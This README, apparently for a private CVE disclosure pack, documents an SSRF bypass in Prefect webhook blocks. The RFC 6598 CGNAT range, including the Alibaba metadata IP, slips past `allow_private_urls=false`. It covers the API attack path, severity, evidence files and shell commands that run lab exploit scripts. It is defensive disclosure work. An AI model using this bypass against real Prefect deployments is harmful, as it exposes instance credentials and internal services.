# prefect-cve — RT-01 proof pack

> **PRIVATE STAGING — do not push or publish.** No CVE has been assigned or recorded. Per the disclosure policy, the full PoC package stays private until a CVE record is published or a vendor fix is released with agreed disclosure.

CVE submission staging pack for a confirmed SSRF hardening bypass in
[PrefectHQ/prefect](https://github.com/PrefectHQ/prefect). The finding was
reproduced end-to-end against the source tree at commit
`9b541bce1baf48c1cfb4807a258a740aa813fc12` (`prefect` 3.9.0), which was also
current `main` HEAD at assessment time. No target source was modified.

## Contents

- [Contents](#contents)
- [Timeline](#timeline)
- [Vulnerabilities found](#vulnerabilities-found)
- [The bug, simply](#the-bug-simply)
- [Attack path](#attack-path)
- [Potential harm](#potential-harm)
- [Affected](#affected)
- [Severity](#severity)
- [What is proven](#what-is-proven)
- [Repo layout](#repo-layout)
- [Reproduce](#reproduce)
- [Report metadata](#report-metadata)
- [Disclosure status](#disclosure-status)
- [Evidence](#evidence)
- [License](#license)

## Timeline

| UTC | Event | Proof |
|---|---|---|
| 2026-12-16T17:02:31Z–17:02:41Z | Webhook block with `allow_private_urls=false` reaches listener via RFC 6598 generic CGNAT address `100.64.0.1` | [report](cve-submission/report_20261216_170756.md) · [evidence/exploit_cgnat_bypass_result.json](evidence/exploit_cgnat_bypass_result.json) |
| 2026-12-16T17:02:38Z | RT-02 default `allow_private_urls=true` reaches loopback listener and returns secret in action event | [evidence/exploit_default_allow_private_result.json](evidence/exploit_default_allow_private_result.json) |
| 2026-12-16T17:02:59Z–17:03:01Z | RT-01 exact Alibaba metadata IP `100.100.100.200` reaches listener with `allow_private_urls=false`; response body with secret returned in `prefect.automation.action.executed` | [evidence/exploit_alibaba_metadata_ip_result.json](evidence/exploit_alibaba_metadata_ip_result.json) |
| 2026-12-16T17:02:41Z | Negative control: `127.0.0.1` with `allow_private_urls=false` is rejected; no listener hit | [evidence/exploit_loopback_blocked_control.json](evidence/exploit_loopback_blocked_control.json) |
| 2026-12-16T17:07:56Z | Final report generated | [report](cve-submission/report_20261216_170756.md) |
| 2026-12-16T17:11:41Z | Duplicate check recorded; no matching public issue, PR, or CVE found for the RFC 6598 bypass | [report §5.3](cve-submission/report_20261216_170756.md) |
| 2026-12-16T17:27:26Z–17:27:55Z | One-command reproduction wrapper passes all four end-to-end cases (RT-01 pair, RT-02 default, blocked-loopback control) and cleans up server/loopback aliases | [pocs/reproduce_rt01.sh](pocs/reproduce_rt01.sh) |
| — | Vendor notification / CNA submission | **Not sent** — see [disclosure/contact-log.md](disclosure/contact-log.md) |

## Vulnerabilities found

| ID | Vulnerability | Severity | CVSS 3.1 | Status |
|---|---|---|---|---|
| RT-01 | Webhook SSRF protection bypass via RFC 6598 CGNAT addresses → metadata/internal-service access with response exfiltration | High | 7.2 `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N` | Confirmed locally; no vendor acknowledgement or CVE |
| RT-02 | Insecure default `allow_private_urls=true` permits loopback SSRF and response exfiltration | Informational | 0.0 (7.2 if treated as a vulnerability) | Confirmed informational; documented default |
| — | OBS-01: actual Alibaba metadata service not contacted; exact IP emulated on loopback | Informational | — | Lab constraint |
| — | OBS-02: unauthenticated default self-hosted API alone not counted as a separate finding | Informational | — | Deployment/configuration context |

Details, evidence, and PoCs: [`cve-submission/report_20261216_170756.md`](cve-submission/report_20261216_170756.md) · Submission draft: [`cve-submission/advisory.md`](cve-submission/advisory.md) · Contact log: [`disclosure/contact-log.md`](disclosure/contact-log.md)

## The bug, simply

Prefect lets an operator harden Webhook blocks with
`allow_private_urls=false`, intending to stop server-side requests to private
or internal addresses. Prefect's check only rejects addresses where Python's
`ipaddress` module says `is_private == True`.

Python 3.12 does not mark the RFC 6598 Shared Address Space `100.64.0.0/10`
as private. It marks those addresses `is_private=False` and
`is_global=False`. Prefect therefore accepts URLs such as
`http://100.100.100.200/...` (Alibaba Cloud ECS metadata) and
`http://100.64.0.1/...` even with the hardening enabled. The `call-webhook`
automation action then stores up to 1000 characters of the HTTP response in
the automation event, so the attacker can read the response through the
events API.

## Attack path

```text
low-privileged API principal (or unauthenticated default self-hosted API)
  -> POST /api/block_documents/  (Webhook block, allow_private_urls=false)
  -> POST /api/automations/      (event trigger -> call-webhook action)
  -> POST /api/events            (trigger matching event)
  -> CallWebhook.act
  -> validate_restricted_url: 100.100.100.200 has is_private=False -> accepted
  -> SSRFProtectedAsyncHTTPTransport: same ip.is_private predicate -> accepted
  -> HTTP request reaches metadata / internal service
  -> response_body copied into prefect.automation.action.executed event
  -> POST /api/events/filter     (attacker reads response body)
```

## Potential harm

- **Confidentiality:** server-side requests to CGNAT/internal services, including the Alibaba Cloud ECS metadata service at `100.100.100.200` and Tailscale or other services in `100.64.0.0/10`.
- **Credential disclosure:** metadata responses can include instance-role credentials or other secrets; the automation event returns up to 1000 characters of the response body.
- **Control bypass:** the attack succeeds specifically when the operator sets `allow_private_urls=false`; the control appears enabled but does not cover this range.
- **Default deployment:** when `PREFECT_SERVER_API_AUTH_STRING` is unset, the self-hosted API is unauthenticated; any client able to reach the API can create the block and automation. If authentication is configured, a low-privileged principal with those permissions is sufficient.
- **Scope:** no filesystem or command execution was demonstrated; this is an SSRF and response-disclosure finding.

## Affected

- `PrefectHQ/prefect` commit `9b541bce1baf48c1cfb4807a258a740aa813fc12` (`prefect` 3.9.0)
- Current `main` HEAD at assessment time was the same commit; no fix is recorded
- Other versions containing the same `ip.is_private`-only validation are likely affected; not systematically verified

## Severity

- **High 7.2** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N` for a low-privileged API principal able to create block documents and automations.
- **7.9** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N` if the self-hosted API is unauthenticated (the default with no auth string configured).
- **Informational 0.0** for RT-02 (documented default `allow_private_urls=true`).

## What is proven

- `validate_restricted_url` rejects `127.0.0.1` and `169.254.169.254` but accepts `100.64.0.1`, `100.100.100.200`, and `100.127.255.254`; Python reports each accepted address as `is_private=False` and `is_global=False`.
- A Webhook block with `allow_private_urls=false` pointing at `http://100.64.0.1:<port>/...` executes; the listener records the request.
- The exact Alibaba metadata IP `100.100.100.200`, emulated on loopback in the lab, reaches the listener with `allow_private_urls=false`; the response body is returned in `prefect.automation.action.executed`.
- The RT-02 default path (`allow_private_urls=true`) reaches `127.0.0.1` and returns the listener secret in the automation event.
- The loopback negative control with `allow_private_urls=false` produces `prefect.automation.action.failed` with a `ValueError` for the private address and zero listener hits.

## Repo layout

- `README.md` — this file
- `AGENTS.md` — agent entry point and rules
- `advisory.json` — machine-readable facts
- `PRIORITY.md` — authorship / first-disclosure record (local-only; no CVE)
- `cve-submission/` — submission-ready advisory, narrative, cost analysis, range verification, report copy, PoC copies, manifest
- `disclosure/contact-log.md` — authoritative contact log
- `disclosure/sent/`, `received/`, `drafts/` — archived outbound/received/draft material (currently empty)
- `pocs/` — self-contained exploit, one-command reproduction wrapper, and standalone listener
- `evidence/` — JSON results, listener logs, request/response evidence, validation output, manifest
- `priority-anchors/` — independent timestamp anchors (not yet available)
- `submission/` — vendor/CNA submission material (not yet prepared)

## Reproduce

### One-command triage reproduction

From the repository root:

```bash
./pocs/reproduce_rt01.sh --source /path/to/prefect --outdir /tmp/rt01-repro
```

The wrapper starts an isolated unauthenticated Prefect server from the source
checkout, adds `100.100.100.200/32` and `100.64.0.1/32` to loopback for the run,
executes all four cases below, then removes the server and only the aliases it
added. It never contacts a real metadata service.

If `--source` is omitted, the wrapper uses a sibling `../prefect-audit` checkout
when present, otherwise it shallow-clones commit
`9b541bce1baf48c1cfb4807a258a740aa813fc12`. If the source checkout has no
usable `.venv`, the wrapper creates one under the run directory and installs
Prefect from source, which may take a few minutes.

Prerequisites: Linux, Python (3.12 was used for the recorded evidence), and
either root, pre-existing loopback aliases, or Docker for the temporary
`100.100.100.200/32` and `100.64.0.1/32` aliases. The wrapper uses a one-shot
`--cap-add NET_ADMIN` container for the aliases when not root.

With default options, it exits zero only when all four cases pass:

1. RT-01 at `100.100.100.200` with `allow_private_urls=false` — listener hit,
   action executed, secret returned in `response_body`.
2. RT-01 at `100.64.0.1` with `allow_private_urls=false` — same proof.
3. RT-02 at `127.0.0.1` with `allow_private_urls=true` — default loopback path.
4. Negative control: `127.0.0.1` with `allow_private_urls=false` — action
   failed with a private-address error and zero listener hits.

Expected output ends with:

```text
[PASS] 01-rt01-alibaba-100.100.100.200
       listener_hits=1 client=100.100.100.200 action=executed response_body='{"secret": "PREFECT_SSRF_PROOF_...", ...}'
[PASS] 02-rt01-cgnat-100.64.0.1
...
[PASS] 04-control-loopback-blocked
       listener_hits=0 client=- action=failed response_body=''
...
RESULT: PASS — end-to-end RT-01 reproduced
```

Artifacts (four JSON results, stderr files, Prefect server log, and the run
database) are written under `--outdir` in `<outdir>/run.*/`.

Verified end-to-end on 2026-12-16T17:27:26Z–17:27:55Z from the submission copy
(`cve-submission/pocs/reproduce_rt01.sh`) with `--source` omitted: it selected
the sibling `prefect-audit` checkout, all four cases passed, the server exited,
and the temporary loopback aliases were removed.

### Manual reproduction

The equivalent raw steps, if you prefer separate terminals. Prerequisites: a
checkout of Prefect at commit `9b541bce1baf48c1cfb4807a258a740aa813fc12`,
Python 3.12, and root or Docker for the loopback aliases.

```bash
# --- Terminal 1: prepare and start the isolated self-hosted server ---
AUDIT=/home/teycir/Repos/prefect-audit
cd "$AUDIT"
python3 -m venv .venv
.venv/bin/pip install -e .

PREFECT_HOME=/tmp/opencode/prefect_home \
PREFECT_API_DATABASE_CONNECTION_URL='sqlite+aiosqlite:////tmp/opencode/prefect_test.db' \
PREFECT_SERVER_ANALYTICS_ENABLED=false \
PREFECT_API_URL=http://127.0.0.1:4200/api \
nohup .venv/bin/prefect server start --host 127.0.0.1 --port 4200 --no-ui &
curl -sS http://127.0.0.1:4200/api/ready
```

```bash
# --- Terminal 1 (cont.): emulate metadata and CGNAT addresses on loopback ---
docker run --rm --net=host --cap-add NET_ADMIN alpine:3.20 sh -c \
  'ip addr add 100.100.100.200/32 dev lo; ip addr add 100.64.0.1/32 dev lo'
```

```bash
# --- Terminal 2: run the PoCs from this repository ---
PACK=/home/teycir/Repos/prefect-cve
AUDIT=/home/teycir/Repos/prefect-audit
cd "$PACK"

# Exact Alibaba metadata IP with the hardening enabled
"$AUDIT/.venv/bin/python" pocs/exploit_ssrf.py \
  --prefect-url http://127.0.0.1:4200/api \
  --bind-host 100.100.100.200 \
  --allow-private-urls false \
  --expect executed

# Generic CGNAT address
"$AUDIT/.venv/bin/python" pocs/exploit_ssrf.py \
  --prefect-url http://127.0.0.1:4200/api \
  --bind-host 100.64.0.1 --allow-private-urls false --expect executed

# Informational default path (loopback allowed)
"$AUDIT/.venv/bin/python" pocs/exploit_ssrf.py \
  --prefect-url http://127.0.0.1:4200/api \
  --bind-host 127.0.0.1 --allow-private-urls true --expect executed

# Negative control (loopback rejected with hardening enabled)
"$AUDIT/.venv/bin/python" pocs/exploit_ssrf.py \
  --prefect-url http://127.0.0.1:4200/api \
  --bind-host 127.0.0.1 --allow-private-urls false --expect blocked
```

The exploit script starts its own in-process listener, creates the Webhook block
and automation, posts the trigger event, and prints a JSON result. The
standalone `pocs/ssrf_listener.py` is also included for separate listener use.

Expected positive proof includes a listener hit from client `100.100.100.200`
and a `prefect.automation.action.executed` payload with `status_code: 200` and
`response_body` containing the listener secret. Clean up after testing:

```bash
docker run --rm --net=host --cap-add NET_ADMIN alpine:3.20 sh -c \
  'ip addr del 100.100.100.200/32 dev lo 2>/dev/null || true; \
   ip addr del 100.64.0.1/32 dev lo 2>/dev/null || true'
# then stop the Prefect server process started above
```

## Report metadata

| Field | Value |
|---|---|
| Target | `PrefectHQ/prefect` (open-source, self-hosted server/API) |
| Tested commit | `9b541bce1baf48c1cfb4807a258a740aa813fc12` (`prefect` 3.9.0) |
| Engagement dir | `/home/teycir/BugBounty/PrefectHQ_prefect/20261216/165423` |
| Report generated | 2026-12-16T17:07:56Z; last amended 2026-12-16T17:11:41Z |
| Report SHA-256 | `3f6394ff50bd7b1e642e9735e52f8988e3fd176dc0fb3ecb3255b0604701ccb3` |
| Scope | Local source audit + live loopback SSRF PoCs; no external metadata service contact |
| Status | FINAL — all claims verified in local authorized lab; RT-01 and RT-02 confirmed |
| Disclosure | Not yet submitted. No vendor or CNA contacted. Intended channel: GitHub private security advisory per `SECURITY.md`. |

## Disclosure status

**Not disclosed.** No vendor email, GitHub Security Advisory, CNA submission,
or public report has been sent or published. The report and PoCs are private
local staging material. Prefect's `SECURITY.md` directs private reports to
GitHub's security advisory feature and says not to open public issues.

Do not publish or push this repository publicly until a CVE record is
published (or a vendor fix is released with agreed disclosure). Do not file
with more than one CNA for the same finding.

## Evidence

- `evidence/exploit_alibaba_metadata_ip_result.json` — exact `100.100.100.200` SSRF and response-exfiltration result
- `evidence/exploit_cgnat_bypass_result.json` — generic `100.64.0.1` bypass result
- `evidence/exploit_default_allow_private_result.json` — RT-02 default path
- `evidence/exploit_loopback_blocked_control.json` — negative control
- `evidence/validate_restricted_url_full.txt` and `validate_restricted_url_controls.txt` — predicate evidence
- `evidence/listener_hits*.jsonl` and `listener*.log` — listener-side records
- `evidence/create_*.json` / `events_*.json` — captured API/event responses
- `evidence/SHA256SUMS.txt` — integrity manifest for evidence and top-level PoC copies

## License

[MIT License](LICENSE) — Copyright (c) 2026 Teycir
